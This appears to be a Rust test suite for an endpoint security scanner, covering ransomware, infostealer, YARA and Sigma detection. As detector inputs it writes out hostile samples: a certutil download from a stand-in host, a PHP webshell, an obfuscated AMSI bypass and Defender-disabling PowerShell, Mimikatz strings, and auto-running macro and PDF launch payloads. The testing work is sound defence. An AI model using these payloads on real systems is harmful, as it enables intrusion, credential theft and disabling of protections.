use chrono::{Duration, Utc};
use ghost_common::{
    EventPayload, EventSource, ProcessEvent, RuleSet, SecurityEvent, Severity, SignatureRule,
    ThreatAlert, Verdict,
};
use ghost_engine::{
    CredentialShield, FirmwareByovdGuard, KillChainCorrelator, NetworkIntelEngine,
    PrivacySanitizer, QuarantineVault, SafetyGuard, SigmaEngine, SignedUpdateEnvelope,
    SignedUpdater, StaticScanner,
};
use std::fs;
use uuid::Uuid;

fn temp_test_dir(name: &str) -> std::path::PathBuf {
    let dir = std::env::temp_dir().join(format!("ghost_test_{}_{}", name, Uuid::new_v4()));
    fs::create_dir_all(&dir).unwrap();
    dir
}

#[test]
fn test_eicar_and_aes256_quarantine_restore() {
    let dir = temp_test_dir("sig_quarantine");
    let test_path = dir.join("ghost_test_payload.txt");
    // Safe non-AV-triggering test signature so host Windows Defender doesn't delete our unit test file
    let sig_str = "GHOST-DEFENDER-VERIFICATION-SIGNATURE-9F8E7D6C5B4A";
    fs::write(&test_path, sig_str).unwrap();

    let mut rules = RuleSet::default();
    rules.signature_rules.push(SignatureRule {
        id: "GHOST-SIG-VERIFY".to_string(),
        name: "Ghost Verification Signature".to_string(),
        description: "Test signature detection".to_string(),
        severity: Severity::High,
        verdict: Verdict::Quarantine,
        mitre_tactic: None,
        patterns: vec![sig_str.to_string()],
        min_matches: 1,
    });

    let scanner = StaticScanner::new(rules, 7.45, Vec::new(), 85);
    let report = scanner.scan_file(&test_path).unwrap();
    assert!(!report.alerts.is_empty(), "Test signature must be detected");

    // Quarantine with AES-256-GCM and verify lossless restore
    let vault = QuarantineVault::open(dir.join("vault")).unwrap();
    let entry = vault.quarantine_file(&test_path, "Signature Test").unwrap();
    assert!(!test_path.exists(), "Original file must be removed after quarantine");

    let restored = vault.restore(entry.id, None).unwrap();
    assert_eq!(fs::read_to_string(&restored).unwrap(), sig_str);

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_magic_bytes_and_unicode_rlo_spoofing() {
    let dir = temp_test_dir("spoof");
    let fake_jpg = dir.join("holiday_photo.jpg");
    fs::write(&fake_jpg, b"MZ\x90\x00\x03\x00\x00\x00FAKE_PE_HEADER").unwrap();

    let rlo_file = dir.join("rapor\u{202E}fdp.exe");
    fs::write(&rlo_file, b"hello").unwrap();

    let scanner = StaticScanner::new(RuleSet::default(), 7.45, Vec::new(), 85);

    let rep_magic = scanner.scan_file(&fake_jpg).unwrap();
    assert!(
        rep_magic.alerts.iter().any(|a| a.rule_id == "GHOST-SPOOF-MAGIC"),
        "PE disguised as .jpg must trigger Magic Bytes spoofing alert"
    );

    let rep_rlo = scanner.scan_file(&rlo_file).unwrap();
    assert!(
        rep_rlo.alerts.iter().any(|a| a.rule_id == "GHOST-SPOOF-RLO"),
        "Unicode RLO filename must trigger GHOST-SPOOF-RLO alert"
    );

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_dns_dga_and_ja3_c2_detection() {
    let net = NetworkIntelEngine::new();

    let dga = net.analyze_domain_dga("xk9q2m1z8a4p.com");
    assert!(dga.is_dga, "Random DGA domain must be flagged");

    let clean = net.analyze_domain_dga("github.com");
    assert!(!clean.is_dga, "Legitimate domain github.com must not be flagged as DGA");

    let ja3 = net.inspect_tls_fingerprint(
        1234,
        Some("72a589da586844d7f0818ce684948eea"),
        None,
        "1.2.3.4:443",
    );
    assert!(ja3.is_some(), "Cobalt Strike JA3 must be detected");
}

#[test]
fn test_infostealer_credential_shield() {
    let chrome_db = r"C:\Users\Victim\AppData\Local\Google\Chrome\User Data\Default\Login Data";

    let blocked = CredentialShield::inspect_credential_access(9999, "stealer.exe", chrome_db);
    assert!(blocked.is_some(), "Untrusted process reading Chrome Login Data must be blocked");

    let allowed = CredentialShield::inspect_credential_access(1200, "chrome.exe", chrome_db);
    assert!(allowed.is_none(), "Legitimate chrome.exe must be allowed");
}

#[test]
fn test_never_kill_os_protection_and_dry_run() {
    let safety = SafetyGuard::new(false, Vec::new());
    let alert_lsass = ThreatAlert {
        id: Uuid::new_v4(),
        timestamp: Utc::now(),
        severity: Severity::Critical,
        rule_id: "TEST-01".to_string(),
        title: "Test".to_string(),
        description: "Test".to_string(),
        verdict: Verdict::KillProcess,
        pid: Some(600),
        target_path: Some(r"C:\Windows\System32\lsass.exe".to_string()),
        remote_addr: None,
        mitre_tactic: None,
    };

    let (eff, reason) = safety.evaluate_safe_verdict(&alert_lsass);
    assert_eq!(eff, Verdict::AlertOnly);
    assert_eq!(reason, Some("never_kill_os_protection"));

    let dry_safety = SafetyGuard::new(true, Vec::new());
    let (eff_dry, reason_dry) = dry_safety.evaluate_safe_verdict(&alert_lsass);
    assert_eq!(eff_dry, Verdict::AlertOnly);
    assert_eq!(reason_dry, Some("dry_run_audit_mode"));
}

#[test]
fn test_pii_secret_masking() {
    let cmd = "curl https://api.example.com --token=SuperSecret99 --password=MyPassword123";
    let masked = PrivacySanitizer::mask_command_line(cmd);
    assert!(!masked.contains("SuperSecret99"));
    assert!(!masked.contains("MyPassword123"));
    assert!(masked.contains("***"));
}

#[test]
fn test_tuf_ed25519_signed_update_and_downgrade_block() {
    let dir = temp_test_dir("tuf");
    let dest = dir.join("rules.json");
    let (priv_hex, pub_hex) = SignedUpdater::generate_keypair_hex();
    let updater = SignedUpdater::from_public_key_hex(&pub_hex).unwrap();

    let env_v2 = SignedUpdateEnvelope {
        version: 2,
        expires_at: Utc::now() + Duration::hours(24),
        is_delta: true,
        payload_json: "{}".to_string(),
    };
    let bytes_v2 = serde_json::to_vec(&env_v2).unwrap();
    let sig_v2 = SignedUpdater::sign_payload_hex(&priv_hex, &bytes_v2).unwrap();

    // Version 1 -> 2 must succeed
    let applied = updater
        .verify_and_apply_tuf_envelope(&bytes_v2, &sig_v2, 1, &dest)
        .unwrap();
    assert_eq!(applied, 2);

    // Replay/Downgrade 2 -> 2 must be blocked!
    let downgrade = updater.verify_and_apply_tuf_envelope(&bytes_v2, &sig_v2, 2, &dest);
    assert!(downgrade.is_err(), "TUF anti-downgrade must reject <= current version");

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_sigma_lolbins_and_killchain_correlation() {
    let sigma = SigmaEngine::new();
    let ev = SecurityEvent::new(
        EventSource::UserModeMonitor,
        EventPayload::Process(ProcessEvent {
            pid: 4242,
            ppid: 100,
            uid: None,
            image_path: r"C:\Windows\System32\certutil.exe".to_string(),
            command_line: "certutil.exe -urlcache -split -f http://evil.test/a.exe".to_string(),
            parent_image: Some("cmd.exe".to_string()),
            sha256: None,
        }),
    );

    let alerts = sigma.evaluate(&ev);
    assert!(!alerts.is_empty(), "Sigma certutil LOLBin rule must fire");

    let mut kc = KillChainCorrelator::new();
    assert!(kc.ingest(&alerts[0]).is_none());

    let mut second = alerts[0].clone();
    second.rule_id = "GHOST-NET-C2".to_string();
    second.title = "C2 Beacon".to_string();
    let incident = kc.ingest(&second);
    assert!(incident.is_some(), "2+ stages on same PID must correlate into KillChainIncident");

    let byovd = FirmwareByovdGuard::audit_system();
    assert!(!byovd.secure_boot_status.is_empty());
}

#[test]
fn test_antigravity_and_riot_vanguard_never_killed() {
    let safety = SafetyGuard::new(false, Vec::new());

    for protected in [
        r"C:\Program Files\Riot Vanguard\vgc.exe",
        r"C:\Riot Games\VALORANT\live\ShooterGame\Binaries\Win64\VALORANT-Win64-Shipping.exe",
        r"C:\Users\PC\AppData\Local\Programs\Antigravity\Antigravity.exe",
        r"C:\Users\PC\AppData\Local\Programs\Antigravity\language_server_windows_x64.exe",
    ] {
        let alert = ThreatAlert {
            id: Uuid::new_v4(),
            timestamp: Utc::now(),
            severity: Severity::Critical,
            rule_id: "TEST-COMPAT".to_string(),
            title: "Compatibility Test".to_string(),
            description: "Should never kill Vanguard or Antigravity".to_string(),
            verdict: Verdict::KillProcess,
            pid: Some(5555),
            target_path: Some(protected.to_string()),
            remote_addr: None,
            mitre_tactic: None,
        };
        let (eff, reason) = safety.evaluate_safe_verdict(&alert);
        assert_eq!(eff, Verdict::AlertOnly, "Must NEVER kill {}", protected);
        assert_eq!(reason, Some("never_kill_os_protection"));
    }
}

#[test]
fn test_embedded_open_source_threat_intel_loaded() {
    let stats = ghost_engine::threat_intel_stats();
    assert!(stats.c2_ips >= 1000, "Expected 1000+ real C2 IPs, got {}", stats.c2_ips);
    assert!(stats.ja3_fingerprints >= 50, "Expected 50+ Abuse.ch JA3 hashes, got {}", stats.ja3_fingerprints);
    assert!(stats.loldrivers_hashes >= 1000, "Expected 1000+ LOLDrivers hashes, got {}", stats.loldrivers_hashes);
}

#[test]
fn test_script_deobfuscation_and_embedded_b64_pe() {
    let dir = temp_test_dir("script_deobf");
    let ps_path = dir.join("dropper.ps1");
    // UTF-16LE Base64 for "amsiInitFailed" ("YQBtAHMAaQBJAG4AaQB0AEYAYQBpAGwAZQBkAA==") + embedded MZ prefix
    let payload = "p`o`w`e`r`s`h`e`l`l -enc YQBtAHMAaQBJAG4AaQB0AEYAYQBpAGwAZQBkAA==\n$bin = 'TVqQAAMAAAAEAAAA//8AALgAAAAAAAAAQAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA'";
    fs::write(&ps_path, payload).unwrap();

    let mut rules = RuleSet::default();
    rules.signature_rules.push(SignatureRule {
        id: "GHOST-SIG-AMSI-BYPASS".to_string(),
        name: "AMSI Bypass".to_string(),
        description: "Detects AMSI bypass after Base64 UTF-16LE decode".to_string(),
        severity: Severity::Critical,
        verdict: Verdict::Quarantine,
        mitre_tactic: None,
        patterns: vec!["amsiInitFailed".to_string()],
        min_matches: 1,
    });

    let scanner = StaticScanner::new(rules, 7.45, Vec::new(), 85);
    let rep = scanner.scan_file(&ps_path).unwrap();
    assert!(
        rep.alerts.iter().any(|a| a.rule_id == "GHOST-SIG-AMSI-BYPASS"),
        "Base64 UTF-16LE obfuscated AMSI bypass must be decoded and caught"
    );
    assert!(
        rep.alerts.iter().any(|a| a.rule_id == "GHOST-SCRIPT-B64-PE"),
        "Embedded Base64 PE header inside script must trigger GHOST-SCRIPT-B64-PE"
    );
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_ransomware_extension_note_and_zeroday_burst() {
    use ghost_common::{AntiRansomwareConfig, FileEvent, FileOperation};
    use ghost_engine::AntiRansomwareShield;

    let dir = temp_test_dir("ransom_v2");
    let mut shield = AntiRansomwareShield::new(AntiRansomwareConfig::default(), dir.join("rb"));

    // 1. Ransom note triggers on File #1
    let note_ev = FileEvent {
        pid: 7771,
        process_name: "evil.exe".to_string(),
        path: r"C:\Users\Store\Documents\README_DECRYPT.txt".to_string(),
        new_path: None,
        operation: FileOperation::Create,
        entropy: None,
        size_bytes: Some(512),
    };
    let a_note = shield.inspect_file_event(&note_ev).expect("Ransom note must fire immediately");
    assert_eq!(a_note.rule_id, "GHOST-RANSOM-NOTE");
    assert_eq!(a_note.verdict, Verdict::KillProcess);

    // 2. Known ransomware extension triggers on File #1 (checks new_path on Rename too!)
    let ext_ev = FileEvent {
        pid: 7772,
        process_name: "lockbit.exe".to_string(),
        path: r"C:\Users\Store\Documents\invoice.pdf".to_string(),
        new_path: Some(r"C:\Users\Store\Documents\invoice.pdf.lockbit".to_string()),
        operation: FileOperation::Rename,
        entropy: Some(7.9),
        size_bytes: Some(4096),
    };
    let a_ext = shield.inspect_file_event(&ext_ev).expect("Known ransomware extension must fire immediately");
    assert_eq!(a_ext.rule_id, "GHOST-RANSOM-EXT");

    // 3. Zero-day unknown extension burst (>=5 files in 10s)
    let mut fired_zd = None;
    for i in 0..5 {
        let zd_ev = FileEvent {
            pid: 7773,
            process_name: "unknown_crypt.exe".to_string(),
            path: format!(r"C:\Users\Store\Documents\doc_{}.pdf", i),
            new_path: Some(format!(r"C:\Users\Store\Documents\doc_{}.zday99", i)),
            operation: FileOperation::Rename,
            entropy: Some(7.8),
            size_bytes: Some(2048),
        };
        fired_zd = shield.inspect_file_event(&zd_ev);
    }
    assert_eq!(
        fired_zd.expect("5 rapid unknown-extension renames must trigger zero-day guard").rule_id,
        "GHOST-RANSOM-ZERODAY-EXT"
    );
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_upgraded_edr_c2_intel_and_ml_packer_scoring() {
    use ghost_engine::{BehavioralEngine, BinaryFeatures, LocalMlScorer};

    let edr = BehavioralEngine::new(RuleSet::default());
    assert!(
        edr.blocked_ip_count() >= 1000,
        "BehavioralEngine must automatically load 1,000+ embedded C2 IPs"
    );

    let sigma = SigmaEngine::new();
    assert!(sigma.rule_count() >= 18, "Expanded SigmaEngine must ship 18+ rules");

    let scorer = LocalMlScorer::new();
    let packed_injector = BinaryFeatures {
        file_entropy: 7.6,
        max_section_entropy: 7.8,
        section_count: 4,
        rwx_section_count: 1,
        suspicious_import_count: 4,
        total_import_count: 12,
        packer_section_hits: 1,
        has_injection_combo: true,
        overlay_ratio: 0.48,
        overlay_entropy: 7.5,
        ep_in_writable_section: true,
        has_tls_callbacks: true,
        ..Default::default()
    };
    let verdict = scorer.score(&packed_injector);
    assert!(verdict.probability >= 0.95, "Packed injector with overlay must score >=95%");
    assert!(verdict.risk_points >= 50);
}

fn rule_ids(report: &ghost_engine::ScanReport) -> Vec<String> {
    report.alerts.iter().map(|a| a.rule_id.clone()).collect()
}

#[test]
fn test_yara_lite_builtin_packs_through_scanner() {
    let dir = temp_test_dir("yara_scan");
    let scanner = StaticScanner::new(RuleSet::default(), 7.45, Vec::new(), 85);
    assert!(scanner.pattern_rule_count() >= 40, "embedded YARA-lite packs must load");

    // PHP webshell → critical YARA hit with evidence in the description
    let shell = dir.join("upload.php");
    fs::write(&shell, b"<?php if(isset($_REQUEST['c'])){ system($_REQUEST['c']); } ?>").unwrap();
    let rep = scanner.scan_file(&shell).unwrap();
    let hit = rep
        .alerts
        .iter()
        .find(|a| a.rule_id == "YARA-Ghost_Webshell_PHP_Request_Exec")
        .expect("webshell must match YARA pack");
    assert_eq!(hit.severity, Severity::Critical);
    assert!(hit.description.contains("$exec@0x"), "alert must carry string evidence");
    assert!(rep.composite_risk_score >= 85);

    // XOR-encrypted PE stub hidden inside a .dat blob
    let blob = dir.join("update.dat");
    let mut payload = vec![0u8; 64];
    payload.extend(b"This program cannot be run in DOS mode".iter().map(|b| b ^ 0x37));
    fs::write(&blob, &payload).unwrap();
    assert!(rule_ids(&scanner.scan_file(&blob).unwrap()).contains(&"YARA-Ghost_PE_XOR_Encoded_Executable".to_string()));

    // Custom rule set replaces the built-ins
    let custom = ghost_engine::PatternRuleSet::compile(
        r#"rule Corp_Canary { meta: severity = "low" strings: $a = "CORP-CANARY-7731" condition: $a }"#,
    )
    .unwrap();
    let scanner2 = StaticScanner::new(RuleSet::default(), 7.45, Vec::new(), 85).with_pattern_rules(std::sync::Arc::new(custom));
    let canary = dir.join("notes.txt");
    fs::write(&canary, b"ref CORP-CANARY-7731").unwrap();
    let rep2 = scanner2.scan_file(&canary).unwrap();
    let a = rep2.alerts.iter().find(|a| a.rule_id == "YARA-Corp_Canary").expect("custom rule");
    assert_eq!(a.verdict, Verdict::AlertOnly, "low severity rules default to alert-only");

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_yara_runs_on_decoded_script_layers_and_archives() {
    use std::io::Write;
    let dir = temp_test_dir("yara_layers");
    let scanner = StaticScanner::new(RuleSet::default(), 7.45, Vec::new(), 85);

    // Defender tampering hidden as [char] codes: only visible after de-obfuscation.
    let hidden = "Set-MpPreference -DisableRealtimeMonitoring $true";
    let mut ps = String::from("$c = ");
    for ch in hidden.chars() {
        ps.push_str(&format!("[char]{}+", ch as u32));
    }
    ps.push_str("''; iex $c");
    let script = dir.join("tune.ps1");
    fs::write(&script, ps).unwrap();
    let ids = rule_ids(&scanner.scan_file(&script).unwrap());
    assert!(ids.contains(&"YARA-Ghost_PS_Defender_Tampering".to_string()), "{:?}", ids);
    assert!(ids.contains(&"GHOST-SCRIPT-HEUR".to_string()), "{:?}", ids);

    // PE with injection strings inside a ZIP → YARA on inner entries
    let zip_path = dir.join("tools.zip");
    let mut w = zip::ZipWriter::new(fs::File::create(&zip_path).unwrap());
    w.start_file("kiwi.exe", zip::write::SimpleFileOptions::default()).unwrap();
    w.write_all(b"MZ\x90\x00 gentilkiwi sekurlsa::logonpasswords mimikatz").unwrap();
    w.finish().unwrap();
    let rep = scanner.scan_file(&zip_path).unwrap();
    let inner = rep
        .alerts
        .iter()
        .find(|a| a.rule_id == "YARA-Ghost_Mimikatz_Binary")
        .expect("YARA must inspect archive entries");
    assert!(inner.title.contains("Inside Archive: kiwi.exe"));

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_weaponized_documents_through_scanner() {
    use std::io::Write;
    let dir = temp_test_dir("docs");
    let scanner = StaticScanner::new(RuleSet::default(), 7.45, Vec::new(), 85);

    let docm = dir.join("invoice.docm");
    let mut w = zip::ZipWriter::new(fs::File::create(&docm).unwrap());
    let opts = zip::write::SimpleFileOptions::default();
    w.start_file("[Content_Types].xml", opts).unwrap();
    w.write_all(b"<Types/>").unwrap();
    w.start_file("word/vbaProject.bin", opts).unwrap();
    w.write_all(b"Attribute VB_Name = \"ThisDocument\"\nSub Document_Open()\nCreateObject(\"WScript.Shell\").Run \"powershell -w hidden\"\nEnd Sub").unwrap();
    w.start_file("word/_rels/settings.xml.rels", opts).unwrap();
    w.write_all(br#"<Relationships><Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://203.0.113.9/t.dotm" TargetMode="External"/></Relationships>"#).unwrap();
    w.finish().unwrap();

    let rep = scanner.scan_file(&docm).unwrap();
    let ids = rule_ids(&rep);
    assert!(ids.contains(&"GHOST-DOC-MACRO-AUTOEXEC".to_string()), "{:?}", ids);
    assert!(ids.contains(&"GHOST-DOC-TEMPLATE-INJECTION".to_string()), "{:?}", ids);
    assert!(rep.composite_risk_score >= 85);

    let pdf = dir.join("statement.pdf");
    fs::write(&pdf, b"%PDF-1.7\n1 0 obj << /Type /Catalog /OpenAction << /S /Launch /F (cmd.exe) /P (/c calc) >> >> endobj\n%%EOF").unwrap();
    assert!(rule_ids(&scanner.scan_file(&pdf).unwrap()).contains(&"GHOST-PDF-LAUNCH".to_string()));

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_new_layers_keep_benign_files_clean() {
    let dir = temp_test_dir("benign");
    let scanner = StaticScanner::new(RuleSet::default(), 7.45, Vec::new(), 85);
    let samples: &[(&str, &[u8])] = &[
        ("build.sh", b"#!/bin/sh\nset -e\ncargo build --release\ncp target/release/app /usr/local/bin/\necho ok\n"),
        ("deploy.ps1", b"param([string]$Env='prod')\nWrite-Host \"Deploying to $Env\"\nGet-ChildItem -Path .\\dist | Copy-Item -Destination \\\\srv\\share\n"),
        ("app.py", b"import socket\nimport subprocess\n\ndef ping(host):\n    return subprocess.call(['ping', '-c', '1', host])\n"),
        ("index.html", b"<html><body><script>document.title='Hello';</script></body></html>"),
        ("report.pdf", b"%PDF-1.4\n1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n%%EOF"),
    ];
    for (name, body) in samples {
        let p = dir.join(name);
        fs::write(&p, body).unwrap();
        let rep = scanner.scan_file(&p).unwrap();
        assert!(rep.alerts.is_empty(), "{} must stay clean, got {:?}", name, rule_ids(&rep));
    }
    let _ = fs::remove_dir_all(&dir);
}
